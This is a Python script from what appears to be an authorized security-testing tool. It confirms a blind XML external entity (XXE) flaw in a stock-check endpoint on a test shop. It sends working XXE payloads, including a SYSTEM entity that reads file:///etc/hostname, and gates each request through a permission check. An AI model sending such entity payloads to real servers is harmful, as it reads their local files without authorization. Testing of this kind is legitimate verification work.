"""Controls for the storeId entity: is "923" the file or just store 1's stock?

Two gated requests: a plain numeric storeId (the endpoint's normal use) and a
SYSTEM entity pointing at a path that does not exist. If the plain store gives
a different number and the missing file gives an error, the earlier 200 "923"
for file:///etc/hostname means the entity WAS resolved and used in the query
(blind, content not reflected). If both give 923, the entity is ignored.
"""
from __future__ import annotations

import json
import sys
import urllib.error
import urllib.request
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT))
from app import mutation  # noqa: E402

UA = "Udjat/1.2 (authorized verifier; two gated control requests)"
URL = "https://ginandjuice.shop/catalog/product/stock"


def body(store_xml: str) -> bytes:
    return (
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        "<stockCheck><productId>1</productId>"
        f"<storeId>{store_xml}</storeId></stockCheck>\n"
    ).encode()


def with_entity(value_xml: str) -> bytes:
    return (
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        f'<!DOCTYPE stockCheck [<!ENTITY udjat {value_xml}>]>\n'
        "<stockCheck><productId>1</productId><storeId>&udjat;</storeId></stockCheck>\n"
    ).encode()


def send(payload: bytes, reason: str) -> tuple[int | None, str]:
    if not mutation.permit("POST", URL, payload, reason):
        raise SystemExit("refused by the mutation gate")
    req = urllib.request.Request(
        URL, data=payload, method="POST",
        headers={"Content-Type": "application/xml", "User-Agent": UA})
    try:
        with urllib.request.urlopen(req, timeout=25) as resp:
            return resp.status, resp.read(2000).decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read(2000).decode("utf-8", "replace")


report = {}
for label, payload, reason in (
        ("store_1", body("1"), "XXE control: plain storeId=1, normal stock check"),
        ("missing_file", with_entity('SYSTEM "file:///nonexistent-udjat-probe"'),
         "XXE control: SYSTEM entity at a path that cannot exist")):
    status, text = send(payload, reason)
    report[label] = {"status": status, "body": text[:300]}
    print(label, status, repr(text[:120]))

# A file whose first line is not a number makes "used in a numeric check"
# visible without printing anything sensitive.
status, text = send(with_entity('SYSTEM "file:///etc/hostname"'),
                   "XXE: re-read /etc/hostname once to pair with the controls")
report["hostname"] = {"status": status, "body": text[:300]}
print("hostname", status, repr(text[:120]))

Path("labs/real-world/gj-r12/xxe-control.json").write_text(
    json.dumps(report, indent=2), encoding="utf-8")
